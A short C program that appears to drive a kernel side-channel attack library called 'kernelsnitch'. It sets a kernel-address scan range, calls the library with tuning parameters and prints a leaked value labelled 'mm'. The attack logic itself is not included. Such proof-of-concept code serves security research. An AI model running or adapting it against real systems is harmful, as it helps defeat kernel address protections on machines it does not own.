#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sched.h>
#include <pthread.h>
#include <sys/syscall.h>
#include "kernelsnitch/utils.h"
#include "kernelsnitch/kernelsnitch.h"
unsigned long long ks_scan_lo = 0xffffffef80000000ULL;
unsigned long long ks_scan_hi = 0xfffffff27ffff000ULL;
int main(void) {
  size_t r = kernelsnitch_param(0x380, 3, sysconf(_SC_NPROCESSORS_ONLN)*2, 16, 1, 0);
  printf("RES mm=%#zx\n", r); fflush(stdout);
  return 0;
}
